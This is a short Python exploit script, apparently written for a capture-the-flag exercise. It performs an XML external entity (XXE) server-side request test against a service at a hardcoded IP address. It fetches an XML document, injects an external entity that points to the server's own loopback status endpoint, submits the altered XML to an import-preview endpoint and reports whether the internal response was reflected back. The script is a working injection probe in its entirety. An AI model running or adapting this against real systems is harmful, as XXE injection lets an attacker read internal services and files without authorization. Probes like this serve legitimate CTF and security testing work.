#!/usr/bin/env python3
"""ALT015: bound one XXE public status loopback fetch to same organizer CTF service."""
import json,time,urllib.request,urllib.error
BASE='http://89.108.127.99:8097'
DOCTYPE=b'<!DOCTYPE m:ClearingEnvelope SYSTEM "file:///app/private/clearing.dtd">'
NARR=b'<m:Narrative>&footer;</m:Narrative>'
OP=urllib.request.build_opener(urllib.request.ProxyHandler({}))
def request(path,body=None):
    req=urllib.request.Request(BASE+path,data=body,
      method='POST' if body is not None else 'GET',
      headers={'User-Agent':'Meridian-CTF-ALT015/1.0','Accept':'application/json,application/xml',
               **({'Content-Type':'application/xml'} if body is not None else {})})
    try:
        with OP.open(req,timeout=12) as res:return res.status,res.read(100000)
    except urllib.error.HTTPError as ex:return ex.code,ex.read(100000)
def main():
    s,original=request('/api/documents/CLR-2610-071.xml')
    print('ALT015 official source',s,len(original))
    if s!=200 or original.count(DOCTYPE)!=1 or original.count(NARR)!=1:return
    altered=original.replace(DOCTYPE,DOCTYPE[:-1]+
      b' [<!ENTITY pub SYSTEM "http://127.0.0.1:8097/api/status">]>',1)
    altered=altered.replace(NARR,b'<m:Narrative>&pub;</m:Narrative>',1)
    time.sleep(2.4)
    s,raw=request('/api/imports/preview',altered)
    try:obj=json.loads(raw)
    except ValueError:obj={}
    if not isinstance(obj,dict):obj={}
    t=obj.get('narrative','')
    if not isinstance(t,str):t=''
    known=('Meridian Settlement Gateway' in t and '"service"' in t and '"build"' in t)
    detail=obj.get('detail','')
    if not isinstance(detail,str):detail=''
    print('ALT015 public booleans',json.dumps({'http':s,'preview_ok':obj.get('ok'),
      'public_status_json_reflected':known,'narrative_length':len(t),
      'detail_has_network_error':'network' in detail.lower(),
      'detail_length':len(detail)},sort_keys=True))
if __name__=='__main__':main()
